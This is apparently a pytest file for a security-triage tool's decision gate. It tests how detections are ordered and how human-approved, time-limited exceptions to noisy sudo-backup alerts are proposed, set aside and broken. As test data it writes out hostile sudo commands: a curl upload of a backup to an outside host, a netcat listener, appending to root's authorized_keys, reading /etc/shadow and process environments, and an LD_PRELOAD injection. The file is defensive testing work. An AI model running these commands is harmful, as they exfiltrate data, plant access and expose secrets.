"""PRT3 (#1308): the gate that sorts — its order, the exceptions it proposes after three false alarms, and the
detections they set aside, said (glorfindel/gate_exceptions.py, glorfindel/decision_queue.py).

The order: the gravity first, always; then the VM's level (`essential` first, PRI1 — the operator's, never the
model's); then the new before the already handled (an incident open on the VM for the same technique); then the
arrival — and the order never admits beyond the room of PRT1. The exceptions (decisions of Jonathan, 29/11): one
proposed after three « False alarm » verdicts on one VM, one rule, one motif — never two; accepted or refused on
its card; seven days; broken by itself on a grave technique, a different motif or a jump of volume, said; never
a grave technique; written in the watch's state; an unreadable state sets nothing aside; two processes keep the
count. And the first real case: the scheduled backup of a bench VM.

Every identifier is made up (repository public): documentation addresses (RFC 5737), 00000000-… GUIDs, example
names. No Azure, no model: `respond` is a fake, the graph behind it reached through it alone.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
import textwrap
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest

from glorfindel import decision_queue as dq
from glorfindel import escalations
from glorfindel import gate_exceptions as gx
from glorfindel.decision_queue import DecisionGate, decide_or_card

SUB = "00000000-0000-0000-0000-0000000000cc"
NIGHT = 86400.0
VM = f"/subscriptions/{SUB}/resourcegroups/rg-example/providers/microsoft.compute/virtualmachines/vm-example-01"


def _vm(name: str = "vm-example-01") -> str:
    return f"/subscriptions/{SUB}/resourceGroups/rg-example/providers/Microsoft.Compute/virtualMachines/{name}"


def _det(rule: str = "sudo-privilege-escalation", ttp: str = "T1548.003", *, vm: str | None = None,
         severity: str = "high", row: dict | None = None, sid: str = "1", event: str = "detection") -> dict:
    """A detection as the RulePoller dispatches it."""
    return {"signal_id": f"rule-{rule}-{abs(hash((rule, sid))) % 10**8:08x}", "event": event, "ttp": ttp,
            "severity": severity, "resource_id": vm or _vm(), "resource_type": "vm", "provider": "azure",
            "timestamp": f"2026-11-27T02:00:0{sid[-1]}+00:00",
            "context": {"rule_name": rule, "run_id": f"watch-{rule}-20261127T020000Z", "asset_name": "vm-example-01",
                        "attribution": "asset"},
            "raw_signal": {"detection_source": "azure_monitor", "first_result_row": row or {}}}


def _sudo(command: str = "/usr/bin/tar czf /var/backups/vm-example-01-20261127.tgz /srv/data",
          account: str = "backup", **kw) -> dict:
    """The bench VM's scheduled backup (cron, 02:00): sudo's line, as the shipped rule reads it."""
    msg = f"{account} : PWD=/home/{account} ; USER=root ; COMMAND={command}"
    return _det(row={"Computer": "vm-example-01", "ProcessName": "sudo", "SyslogMessage": msg}, **kw)


def _ransomware(**kw) -> dict:
    return _det("ransomware-disk-write", "T1486", row={"Computer": "vm-example-01", "MaxWrite": 80.0}, **kw)


class _Clock:
    def __init__(self) -> None:
        self.t = 1000.0

    def __call__(self) -> float:
        return self.t


class _Graph:
    """The graph: a card for a human, as `escalate_to_human` writes it — the model behind it, counted here."""

    def __init__(self) -> None:
        self.seen: list[dict] = []

    def __call__(self, data: dict) -> dict:
        self.seen.append(data)
        escalations.record(signal_id=data["signal_id"], resource_id=data["resource_id"], action="",
                           escalation_type="low_confidence", reason="the model is unsure: a card for a human",
                           rule_name=data["context"]["rule_name"], ttp=data["ttp"], severity=data["severity"],
                           source="real")
        return {"signal": data, "escalate": True, "decision_model": "example/model"}


def _cards(kind: str | None = None) -> list[dict]:
    return [e for e in escalations.all_escalations() if kind is None or e.get("escalation_type") == kind]


def _false_alarm(card_id: str) -> None:
    """The operator in TO JUDGE: « wrong · false alarm », the card acknowledged."""
    escalations.set_verdict(card_id, "wrong", cause="false_alarm")
    escalations.resolve(card_id)


def _night(gate, clock, graph, n: int, **kw) -> tuple:
    clock.t += NIGHT
    return decide_or_card(_sudo(sid=str(n), **kw), graph, gate)


def _three_false_alarms(gate, clock, graph, start: int = 1) -> None:
    for n in range(start, start + 3):
        state, _why, _wait = _night(gate, clock, graph, n)
        assert state is not None
        _false_alarm(_cards("low_confidence")[-1]["id"])


def _accepted(now=None) -> str:
    gx.refresh(now=now)
    card = _cards(gx.PROPOSAL_TYPE)[-1]
    escalations.answer_exception(card["id"], True)
    gx.refresh(now=now)
    (key,) = json.loads(gx.STORE.read_text())["exceptions"]
    return key


# ── the order of the gate ─────────────────────────────────────────────────────────────────────────

class _Autonomy:
    def __init__(self, essential=()) -> None:
        self.essential = set(essential)

    def level_of(self, name: str) -> str:
        return "essential" if name in self.essential else "standard"


class _Incidents:
    def __init__(self, ttps: dict) -> None:
        self.ttps = ttps

    def get_active(self, resource_id: str):
        t = self.ttps.get(resource_id)
        return SimpleNamespace(ttps=t, confirmed=[], confirmed_at={}) if t is not None else None


def test_order_of_reads_the_level_and_the_already_handled_never_the_model():
    autonomy = _Autonomy({"vm-db-prod"})
    assert dq.order_of(_ransomware(vm=_vm("vm-db-prod")), autonomy=autonomy) == (0, 0)
    assert dq.order_of(_ransomware(vm=_vm("vm-web-01")), autonomy=autonomy) == (1, 0)
    handled = _Incidents({_vm("vm-web-01"): ["T1486"], _vm("vm-dev-01"): ["T1110.001"]})
    assert dq.order_of(_ransomware(vm=_vm("vm-web-01")), handled, autonomy) == (1, 1)
    assert dq.order_of(_ransomware(vm=_vm("vm-dev-01")), handled, autonomy) == (1, 0)    # another technique
    # What cannot be read ranks first, never later: a config that raises, an incident registry that raises.
    broken = SimpleNamespace(level_of=lambda name: 1 / 0)
    assert dq.order_of(_ransomware(), SimpleNamespace(get_active=lambda rid: 1 / 0), broken) == (0, 0)


def _full_gate():
    """A gate whose room of the grave ones takes one decision (per_min 2, low 1), filled for the minute."""
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock, per_min=2, low_per_min=1)
    for i in "ab":
        state, _w, _s = decide_or_card(_det(f"rule-{i}", "T1486", vm=_vm(f"vm-fill-{i}"), row={"x": i}), graph, gate)
        assert state is not None
    return clock, graph, gate


def _ordered(monkeypatch, essential=(), handled=None):
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config",
                        lambda *a, **k: SimpleNamespace(autonomy=_Autonomy(essential)))
    return _Incidents(handled or {})


def _retry(data, graph, gate, incidents=None):
    state, why, wait_s = decide_or_card(data, graph, gate, incidents=incidents)
    return "decided" if state is not None else ("order" if why.startswith("rangée") else "wait")


def test_the_level_ranks_the_grave_ones_that_wait_essential_first(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    standard, essential = _ransomware(vm=_vm("vm-web-01")), _ransomware(vm=_vm("vm-db-prod"))
    assert _retry(standard, graph, gate, incidents) == "wait"        # told first
    assert _retry(essential, graph, gate, incidents) == "wait"
    clock.t += 61                                                     # the room is back
    assert _retry(standard, graph, gate, incidents) == "order"       # it retries first: behind the essential one
    assert _retry(essential, graph, gate, incidents) == "decided"
    assert _retry(standard, graph, gate, incidents) in ("decided", "wait")
    assert [d["resource_id"] for d in graph.seen[2:3]] == [_vm("vm-db-prod")]


def test_the_gravity_first_always_a_compromise_on_a_standard_vm_before_a_grave_one_on_an_essential(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    grave_essential = _ransomware(vm=_vm("vm-db-prod"))
    compromise = _det("ssh-brute-force", "T1110.001", vm=_vm("vm-web-01"), severity="critical",
                      row={"SourceIP": "203.0.113.7", "Correlation": "ssh-login-after-brute-force"})
    assert dq.gravity(compromise) == dq.CRITICAL
    assert _retry(grave_essential, graph, gate, incidents) == "wait"
    assert _retry(compromise, graph, gate, incidents) == "wait"
    clock.t += 61
    assert _retry(grave_essential, graph, gate, incidents) == "order"    # the level never passes the gravity
    assert _retry(compromise, graph, gate, incidents) == "decided"


def test_the_new_before_the_already_handled_at_equal_level(monkeypatch):
    incidents = _ordered(monkeypatch, handled={_vm("vm-web-01"): ["T1486"]})
    clock, graph, gate = _full_gate()
    handled, new = _ransomware(vm=_vm("vm-web-01")), _ransomware(vm=_vm("vm-web-02"))
    assert _retry(handled, graph, gate, incidents) == "wait"
    assert _retry(new, graph, gate, incidents) == "wait"
    clock.t += 61
    assert _retry(handled, graph, gate, incidents) == "order"
    assert _retry(new, graph, gate, incidents) == "decided"


def test_then_the_arrival_at_equal_rank(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    first, second = _ransomware(vm=_vm("vm-web-01")), _ransomware(vm=_vm("vm-web-02"))
    assert _retry(first, graph, gate, incidents) == "wait"
    assert _retry(second, graph, gate, incidents) == "wait"
    clock.t += 61
    assert _retry(second, graph, gate, incidents) == "order"              # equal rank: the first told passes
    assert _retry(first, graph, gate, incidents) == "decided"


def test_after_a_long_wait_only_the_gravity_and_the_arrival_rank_it_none_starves():
    """ORDER_AGE_S: a standard one that waited that long, retrying, is no longer held behind a newer essential one."""
    clock = _Clock()
    gate = DecisionGate(clock=clock, per_min=1, low_per_min=0)
    fill = _ransomware(vm=_vm("vm-fill"))
    kind, _why, ticket = gate.admit(fill, order=(1, 0))
    assert kind == "" and ticket                       # in flight: the room taken
    old, newer = _ransomware(vm=_vm("vm-web-03")), _ransomware(vm=_vm("vm-db-prod"))
    assert gate.admit(old, order=(1, 0))[0] == "wait"
    while clock.t < 1000 + dq.ORDER_AGE_S:
        clock.t += dq.IN_FLIGHT_RECHECK_S
        assert gate.admit(old, order=(1, 0))[0] == "wait"
    assert gate.admit(newer, order=(0, 0))[0] == "wait"
    gate.spent(fill, {"signal": fill}, ticket)         # its reserve given back, no call made
    assert gate.admit(newer, order=(0, 0))[0] == "order"
    assert gate.admit(old, order=(1, 0))[0] == ""


def test_a_waiting_one_that_never_comes_back_holds_no_other_and_the_order_never_passes_the_room(monkeypatch):
    incidents = _ordered(monkeypatch, essential={"vm-db-prod"})
    clock, graph, gate = _full_gate()
    gone, other = _ransomware(vm=_vm("vm-db-prod")), _ransomware(vm=_vm("vm-web-01"))
    assert _retry(gone, graph, gate, incidents) == "wait"
    assert _retry(other, graph, gate, incidents) == "wait"
    clock.t += 61 + dq.ORDER_STALE_S + 1                                   # the essential one left its queue
    assert _retry(other, graph, gate, incidents) == "decided"
    # The room of PRT1 holds: two graves a minute here, never three, whatever the order.
    for i in range(3):
        _retry(_ransomware(vm=_vm(f"vm-web-1{i}")), graph, gate, incidents)
    assert len(graph.seen) <= 2 + 2


def test_a_low_detection_is_never_ranked_it_never_waits(monkeypatch):
    incidents = _ordered(monkeypatch)
    clock, graph, gate = _full_gate()
    assert _retry(_ransomware(vm=_vm("vm-web-01")), graph, gate, incidents) == "wait"
    clock.t += 61
    state, why, wait_s = decide_or_card(_sudo(vm=_vm("vm-web-02")), graph, gate, incidents=incidents)
    assert state is not None and wait_s == 0          # the low class's room: no grave one ranks it


# ── the motif ─────────────────────────────────────────────────────────────────────────────────────

def test_the_motif_is_the_rule_the_account_how_and_the_command_with_its_file_names_dated():
    m = gx.motif_of(_sudo())
    assert m == {"rule": "sudo-privilege-escalation", "account": "backup", "how": "PWD=/home/backup ; USER=root",
                 "command": "/usr/bin/tar czf /var/backups/vm-example-#-#.tgz /srv/data"}
    assert gx.motif_of(_sudo("/usr/bin/tar czf /var/backups/vm-example-01-20261128.tgz /srv/data")) == m
    assert gx.motif_of(_sudo("/usr/bin/rm -rf /var/backups/vm-example-01-20261128.tgz")) != m
    assert gx.motif_of(_sudo(account="admin"))["account"] == "admin"


def _line(fields: str, command: str = "/usr/bin/tar czf /var/backups/vm-example-01-20261127.tgz /srv/data",
          account: str = "backup", **kw) -> dict:
    return _det(row={"Computer": "vm-example-01", "ProcessName": "sudo",
                     "SyslogMessage": f"{account} : {fields}COMMAND={command}"}, **kw)


@pytest.mark.parametrize("one,other", [
    ("/usr/bin/rsync -a /srv/ backup@10.0.0.5:/b", "/usr/bin/rsync -a /srv/ backup@203.0.113.66:/b"),
    ("/usr/bin/curl http://10.0.0.5:8080/", "/usr/bin/curl http://198.51.100.7:4444/"),
    ("/usr/bin/chmod 0644 /srv/f", "/usr/bin/chmod 4755 /srv/f"),
    ("/usr/bin/dd if=/dev/sda1 of=/var/backups/disk.img count=10", "/usr/bin/dd if=/dev/sda9 of=/var/backups/disk.img count=99999"),
    ("/usr/bin/cat /dev/sda1", "/usr/bin/cat /dev/sda9"),
    ("/usr/bin/cp /srv/x /srv/backup/10.0.0.5", "/usr/bin/cp /srv/x /srv/backup/203.0.113.66"),
    ("/usr/bin/nc -l 4444", "/usr/bin/nc -l 8080"),
    ("/usr/bin/tar czf /var/2026/x.tgz", "/usr/bin/tar czf /var/2027/x.tgz"),          # a directory stays
    ("/usr/bin/echo>&1", "/usr/bin/echo>&2"),
    ("/usr/bin/echo x >&1", "/usr/bin/echo x >&2"),
    ("/usr/bin/cat //dev/sda1", "/usr/bin/cat //dev/sda9"),
    ("/usr/bin/cat /proc/1234/environ", "/usr/bin/cat /proc/5678/environ"),
    ("/usr/bin/cat /proc/self/fd/1", "/usr/bin/cat /proc/self/fd/2"),
    ("/usr/bin/ls /net/nas1", "/usr/bin/ls /net/nas2"),
    ("/usr/bin/ls /sys/block/sda1", "/usr/bin/ls /sys/block/sda2"),
    ("/usr/bin/ls /run/lock1", "/usr/bin/ls /run/lock2"),
    ("/usr/bin/cp /srv/x /srv/./a-1.tgz", "/usr/bin/cp /srv/x /srv/./a-2.tgz"),
    ("/usr/local/bin/backup2 /var/backups/a-1.tgz", "/usr/local/bin/backup3 /var/backups/a-1.tgz"),     # the program
    ("/usr/bin/nice -n 10 /usr/local/bin/backup2 /x", "/usr/bin/nice -n 10 /usr/local/bin/backup3 /x"),   # past a wrapper
])
def test_what_gives_a_power_is_never_normalized(one, other):
    """An address, a host:port, a mode, a counter, a device, a directory, the system's trees, a program: as they are
    (review of PRT3, the reviewer's probes)."""
    a, b = gx.motif_of(_sudo(one)), gx.motif_of(_sudo(other))
    assert a is not None and a != b


@pytest.mark.parametrize("command", [
    "/usr/bin/cp /srv/x /srv/a-١.tgz",                 # an Arabic digit: no motif, never read « # »
    "/usr/bin/cp /srv/x /srv/a b",                # a blank that is no ASCII space
    "/usr/bin/tar\tczf /var/backups/a-1.tgz",          # a tab
    "/usr/bin/tar  czf /var/backups/a-1.tgz",          # two spaces
    "/usr/bin/cat /etc/sudoers.d/10-app",              # sudoers, and /etc/
])
def test_unicode_or_a_blank_that_is_no_ascii_space_has_no_motif(command):
    assert gx.motif_of(_sudo(command)) is None


def test_sudo_says_every_field_before_the_command_and_env_has_no_motif():
    cron = gx.motif_of(_sudo())
    as_postgres = gx.motif_of(_line("PWD=/home/backup ; USER=postgres ; "))
    with_tty = gx.motif_of(_line("TTY=pts/0 ; PWD=/home/backup ; USER=root ; "))
    unknown_tty = gx.motif_of(_line("TTY=unknown ; PWD=/home/backup ; USER=root ; "))
    elsewhere = gx.motif_of(_line("PWD=/srv/other ; USER=root ; "))
    group = gx.motif_of(_line("PWD=/home/backup ; USER=root ; GROUP=disk ; "))
    spaces = gx.motif_of(_line("PWD=/home/backup USER=root "))       # as the agent writes it: one motif
    assert as_postgres["how"] == "PWD=/home/backup ; USER=postgres" and as_postgres != cron
    assert with_tty["how"] == "TTY=pts/0 ; PWD=/home/backup ; USER=root" and with_tty != cron
    assert unknown_tty == cron                                         # TTY=unknown: no terminal
    assert elsewhere != cron and group != cron and group["how"].endswith("GROUP=disk")
    assert spaces == cron
    assert gx.motif_of(_line("PWD=/home/backup ; ENV=LD_PRELOAD=/tmp/x.so ; USER=postgres ; ")) is None
    assert gx.motif_of(_line("PWD=/home/backup ; ENV=PATH=/srv/bin ; USER=root ; ")) is None


@pytest.mark.parametrize("command", [
    "/bin/bash",                                       # sudo -i, sudo -s: COMMAND= the shell
    "/usr/bin/su -",
    "/usr/bin/python3",                                # an interpreter without a script
    "/usr/bin/vim /srv/notes",                         # an editor that opens a shell
    "/usr/bin/less /var/log/syslog",                   # a pager
    "/usr/bin/cat /etc/shadow",
    "/usr/sbin/visudo",
    "/usr/bin/chmod 4755 /usr/local/bin/x",            # setuid
    "/usr/bin/tee -a /root/.ssh/authorized_keys",
    "/usr/bin/crontab -e",
    "/usr/bin/cp /srv/job /etc/cron.d/job",
])
def test_a_root_shell_or_a_command_of_adm1s_list_is_never_excepted(command):
    """Decision of Jonathan, 30/11 (« Jamais »): it stays a card each time, as ADM1 decided."""
    assert gx.motif_of(_sudo(command)) is None


def test_the_configs_sensitive_commands_too_and_an_unreadable_config_gives_no_motif(monkeypatch):
    cfg = SimpleNamespace(expected_sudo=SimpleNamespace(sensitive_commands=["/var/backups"]))
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config", lambda *a, **k: cfg)
    assert gx.motif_of(_sudo()) is None
    monkeypatch.setattr("glorfindel.config.load_glorfindel_config", lambda *a, **k: 1 / 0)
    assert gx.motif_of(_sudo()) is None


@pytest.mark.parametrize("command", [
    "/tmp/backup.sh",
    "/usr/bin/python3 /var/tmp/backup.py",
    "/dev/shm/x /var/backups/a-1.tgz",
    "/run/user/1000/job",
    "/run/shm/job",
    "/usr/bin/env FOO=1 /tmp/job",
])
def test_a_program_or_a_script_where_anyone_may_write_has_no_motif(command):
    assert gx.motif_of(_sudo(command)) is None


def test_only_the_shipped_sudo_reader_gives_a_motif_never_auditd_nor_a_clients_rule():
    auditd = _det("auditd-sensitive-root-command", "T1059.004",
                  row={"Syscall": ['type=SYSCALL msg=audit(1.0:1) auid=1000 euid=0 key="root_command"'],
                       "Execve": ['type=EXECVE msg=audit(1.0:1) argc=1 a0="tar"']})
    client = _det("client-sudo", row=_sudo()["raw_signal"]["first_result_row"])
    columns = _det(row={"LoginAccount": "svc", "AuditCommand": "/usr/bin/tar czf /var/backups/a-1.tgz"})
    other_emitter = _det(row={**_sudo()["raw_signal"]["first_result_row"], "ProcessName": "logger"})
    other_ttp = {**_sudo(), "ttp": "T1059.004"}
    for data in (auditd, client, columns, other_emitter, other_ttp):
        assert gx.motif_of(data) is None


def test_three_root_shells_judged_false_alarms_propose_nothing():
    """sudo -i, three nights, three « False alarm »: never a proposal (decision of Jonathan, 30/11)."""
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2, 3):
        state, _why, _w = _night(gate, clock, graph, n, command="/bin/bash", account="admin")
        assert state is not None
        card = _cards("low_confidence")[-1]
        assert "motif" not in card
        _false_alarm(card["id"])
    assert gx.refresh() == 0 and not _cards(gx.PROPOSAL_TYPE)


@pytest.mark.parametrize("data", [
    _sudo("/usr/bin/tar czf /tmp/x " + "a" * 400),                     # not read whole: no motif
    _det(row={"SyslogMessage": "backup : PWD=/x ; USER=root ; COMMAND=/bin/a COMMAND=/bin/b"}),    # ambiguous
    _det(row={"OmittedRows": [{"x": "1"}], "OmittedCount": 2}),        # a summary of several rows
    _det(row={"SourceIP": "203.0.113.9"}),                             # neither an account nor a command
    _det(row={"LoginAccount": "svc-batch"}),                           # an account without a command
    {**_sudo(), "context": {"rule_name": "sudo-privilege-escalation", "run_id": "run-20261127"}},  # not the poller's
])
def test_a_row_not_read_whole_has_no_motif(data):
    assert gx.motif_of(data) is None


def test_a_card_carries_the_motif_of_its_detection_and_a_card_of_two_motifs_is_mixed():
    graph, gate, clock = _Graph(), DecisionGate(clock=_Clock()), _Clock()
    decide_or_card(_sudo(sid="1"), graph, gate)
    (card,) = _cards("low_confidence")
    assert card["motif"] == gx.motif_of(_sudo())
    clock.t += NIGHT
    gate = DecisionGate(clock=clock)
    decide_or_card(_sudo("/usr/bin/curl -T /var/backups/x http://198.51.100.7/", sid="2"), graph, gate)
    (card,) = _cards("low_confidence")                 # folded into the pending one: two motifs, mixed
    assert card["occurrences"] == 2 and card["motif_mixed"] is True
    # A card written outside a detection's decision carries none.
    escalations.record(signal_id="posture-x", resource_id=_vm(), action="", escalation_type="posture_gap", reason="x")
    assert "motif" not in _cards("posture_gap")[0]


# ── proposed after three false alarms, never two ─────────────────────────────────────────────────

def test_two_false_alarms_propose_nothing_the_third_does():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2):
        _night(gate, clock, graph, n)
        _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 0 and not _cards(gx.PROPOSAL_TYPE)
    _night(gate, clock, graph, 3)
    _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 1
    (card,) = _cards(gx.PROPOSAL_TYPE)
    p = card["gate_exception"]
    assert (p["rule"], p["account"], p["base"], len(p["cards"])) == ("sudo-privilege-escalation", "backup", 1, 3)
    assert card["status"] == "pending" and not escalations.is_decision(card)
    assert gx.refresh() == 0                           # proposed once, never twice
    # Nothing changes until a human answers: the next detection still goes to the model.
    state, _why, _w = _night(gate, clock, graph, 4)
    assert state is not None


@pytest.mark.parametrize("change", [
    {"source": "exercise"},                            # an exercise's card never counts
    {"ttp": "T1486"},                                  # nor a grave technique's
    {"severity": "critical"},                          # nor a compromise's
    {"motif_mixed": True},                             # nor a card of two motifs
])
def test_false_alarms_that_never_count(change):
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    lines = [json.loads(x) for x in escalations._STORE.read_text().splitlines()]
    escalations._STORE.write_text("".join(json.dumps({**e, **change}) + "\n" for e in lines))
    assert gx.refresh() == 0 and not _cards(gx.PROPOSAL_TYPE)


def test_a_wrong_of_another_cause_or_unsaid_is_no_false_alarm():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    for n in (1, 2, 3):
        _night(gate, clock, graph, n)
        escalations.set_verdict(_cards("low_confidence")[-1]["id"], "wrong")      # no cause
        escalations.resolve(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 0


# ── accepted, refused ─────────────────────────────────────────────────────────────────────────────

def test_accepted_it_sets_aside_the_motif_seven_days_counted_never_silent():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    t0 = datetime.now(timezone.utc)
    key = _accepted(now=t0)
    x = json.loads(gx.STORE.read_text())["exceptions"][key]
    assert gx._parse(x["expires_at"]) - gx._parse(x["accepted_at"]) == timedelta(days=7)
    seen, cards = len(graph.seen), len(escalations.all_escalations())
    data = _sudo(sid="4")
    assert gx.screen(data, now=t0 + timedelta(days=6, hours=23)).startswith(gx.SET_ASIDE)
    state, why, wait_s = decide_or_card(_sudo(sid="5"), graph, gate)
    assert state is None and why.startswith(gx.SET_ASIDE) and wait_s == 0
    assert len(graph.seen) == seen and len(escalations.all_escalations()) == cards    # no call, no card
    # Counted: the exception, the watch's total, the journal, the view (/api/state), the report.
    st = json.loads(gx.STORE.read_text())
    assert st["exceptions"][key]["set_aside"] == 2 and st["set_aside_total"] == 2
    journal = [json.loads(x) for x in gx.JOURNAL.read_text().splitlines()]
    assert [e["event"] for e in journal].count("set_aside") == 2
    v = gx.view()
    assert v["total"] == 2 and v["vms"][VM]["set_aside"] == 2
    assert "SET ASIDE 2 detection(s)" in v["vms"][VM]["said"]
    s = gx.summary()
    assert (s["set_aside"], s["accepted"], s["proposed"], s["live"]) == (2, 1, 1, 1)
    assert s["by_rule"] == {"sudo-privilege-escalation": 2}


def test_the_seven_days_end_it_and_the_detection_goes_to_the_model():
    clock, graph = _Clock(), _Graph()
    _three_false_alarms(DecisionGate(clock=clock), clock, graph)
    t0 = datetime.now(timezone.utc)
    key = _accepted(now=t0)
    assert gx.screen(_sudo(sid="4"), now=t0 + timedelta(days=7)) == ""
    st = json.loads(gx.STORE.read_text())
    assert key not in st["exceptions"] and st["ended"][-1]["why"] == "expired"
    assert gx.summary()["expired"] == 1


def test_refused_nothing_changes_and_it_is_proposed_again_only_after_three_new_false_alarms():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    gx.refresh()
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[-1]["id"], False)
    gx.refresh()
    st = json.loads(gx.STORE.read_text())
    assert not st["exceptions"] and st["ended"][-1]["why"] == "refused"
    assert gx.screen(_sudo(sid="9")) == ""
    for n in (4, 5):
        _night(gate, clock, graph, n)
        _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 0                           # two new ones: not yet
    _night(gate, clock, graph, 6)
    _false_alarm(_cards("low_confidence")[-1]["id"])
    assert gx.refresh() == 1
    with pytest.raises(ValueError):                    # answered once
        escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[0]["id"], True)


def test_a_card_the_watch_did_not_propose_is_never_taken():
    escalations.record(signal_id="gate-exception-forged", resource_id=_vm(), action="", escalation_type=gx.PROPOSAL_TYPE,
                       reason="forged", gate_exception={"rule": "sudo-privilege-escalation", "account": "backup",
                                                        "command": "/usr/bin/tar", "vm": _vm().lower(), "base": 99})
    escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[0]["id"], True)
    gx.refresh()
    assert not json.loads(gx.STORE.read_text())["exceptions"]
    with pytest.raises(ValueError):                    # answered once
        escalations.answer_exception(_cards(gx.PROPOSAL_TYPE)[0]["id"], False)
    escalations.record(signal_id="posture-y", resource_id=_vm(), action="", escalation_type="posture_gap", reason="y")
    with pytest.raises(ValueError):                    # a card that proposes nothing
        escalations.answer_exception(_cards("posture_gap")[0]["id"], True)


# ── it breaks by itself, said ─────────────────────────────────────────────────────────────────────

def _live_exception():
    clock, graph = _Clock(), _Graph()
    gate = DecisionGate(clock=clock)
    _three_false_alarms(gate, clock, graph)
    key = _accepted()
    clock.t += NIGHT
    return clock, graph, gate, key


def test_a_grave_technique_on_its_vm_breaks_it_and_is_decided():
    clock, graph, gate, key = _live_exception()
    seen = len(graph.seen)
    state, _why, _w = decide_or_card(_ransomware(), graph, gate)
    assert state is not None and len(graph.seen) == seen + 1
    st = json.loads(gx.STORE.read_text())
    assert key not in st["exceptions"] and st["ended"][-1]["why"] == "grave"
    (broken,) = _cards(gx.BROKEN_TYPE)
    assert "a grave technique on its VM" in broken["reason"]
    assert gx.screen(_sudo(sid="7")) == ""             # ended: the backup goes to the model again


def test_a_different_motif_of_its_rule_breaks_it_and_goes_to_the_model():
    clock, graph, gate, key = _live_exception()
    state, _why, _w = decide_or_card(_sudo("/usr/bin/curl -T /var/backups/x.tgz http://198.51.100.7/", sid="7"),
                                     graph, gate)
    assert state is not None
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "motif"
    assert "a different motif" in _cards(gx.BROKEN_TYPE)[0]["reason"]


def test_another_account_or_a_row_not_read_whole_breaks_it_too():
    for data in (_sudo(account="admin", sid="7"), _det(row={"SyslogMessage": "x : PWD=/ ; USER=root ; COMMAND=a COMMAND=b"})):
        clock, graph, gate, key = _live_exception()
        assert gx.screen(data) == ""
        assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "motif"
        escalations._STORE.unlink()
        gx.STORE.unlink()


def test_a_jump_of_volume_breaks_it_beyond_three_times_its_base_in_an_hour():
    clock, graph, gate, key = _live_exception()
    t = datetime.now(timezone.utc) + timedelta(days=1)
    for i in range(gx.VOLUME_FACTOR):                  # the base is 1: three in the hour are set aside
        assert gx.screen(_sudo(sid=str(10 + i)), now=t + timedelta(minutes=i)).startswith(gx.SET_ASIDE)
    assert gx.screen(_sudo(sid="20"), now=t + timedelta(minutes=10)) == ""      # the fourth breaks it
    st = json.loads(gx.STORE.read_text())
    assert st["ended"][-1]["why"] == "volume" and st["ended"][-1]["set_aside"] == 3
    assert "a jump of volume" in _cards(gx.BROKEN_TYPE)[0]["reason"]
    assert gx.summary()["broken"] == {"volume": 1}


def test_the_hour_slides_three_a_night_is_no_jump():
    clock, graph, gate, key = _live_exception()
    t = datetime.now(timezone.utc) + timedelta(days=1)
    for night in range(3):
        for i in range(gx.VOLUME_FACTOR):
            at = t + timedelta(days=night, minutes=i)
            assert gx.screen(_sudo(sid=str(night * 10 + i)), now=at).startswith(gx.SET_ASIDE)


def test_a_grave_technique_is_never_set_aside_whatever_the_state_says():
    """A state that excepts the very row of a grave detection: it still goes on, and breaks the VM's exceptions."""
    rid = _vm().lower()
    motif = gx.motif_of(_sudo())
    data = {**_sudo(), "ttp": "T1486"}                  # the backup's very row, forged grave: its exception's key
    now = datetime.now(timezone.utc)
    x = {**motif, "vm": rid, "base": 99, "recent": [], "set_aside": 0, "accepted_at": now.isoformat(),
         "expires_at": (now + timedelta(days=7)).isoformat()}
    state = {**gx._fresh(now), "exceptions": {gx.key_of(rid, motif): x}}
    gx._save(state)
    assert gx.screen(data) == ""
    assert json.loads(gx.STORE.read_text())["ended"][-1]["why"] == "grave"


def test_an_exercise_detection_is_never_set_aside(monkeypatch):
    clock, graph, gate, key = _live_exception()
    monkeypatch.setattr(dq, "_source", lambda data: "exercise")
    assert gx.screen(_sudo(sid="7")) == ""
    assert key in json.loads(gx.STORE.read_text())["exceptions"]       # nor broken: the same motif


def test_the_watch_pass_runs_every_minute_and_says_its_lines(monkeypatch):
    from glorfindel.watch.local_reads import LocalReads
    said, seen = [], []
    hk = SimpleNamespace(dry_run=False, _say_channel=said.append)
    monkeypatch.setattr(gx, "refresh", lambda **kw: (seen.append(kw["dry_run"]), kw["say"]("x")))
    LocalReads._gate_exceptions(hk)
    assert seen == [False] and said == ["Exceptions : x"]
    assert gx.refresh.__name__ == "<lambda>" and gx.SET_ASIDE == "écartée par l'exception"


# ── an unreadable state, two processes ────────────────────────────────────────────────────────────

def test_an_unreadable_state_sets_nothing_aside_is_never_rewritten_and_is_said(caplog):
    clock, graph, gate, key = _live_exception()
    gx.STORE.write_text("{ not json")
    state, _why, _w = decide_or_card(_sudo(sid="7"), graph, gate)
    assert state is not None                            # to the model
    assert gx.refresh() == 0
    assert gx.STORE.read_text() == "{ not json"         # kept as it is, for a human
    assert "unreadable" in gx.view()["error"] and "unreadable" in gx.summary()["error"]
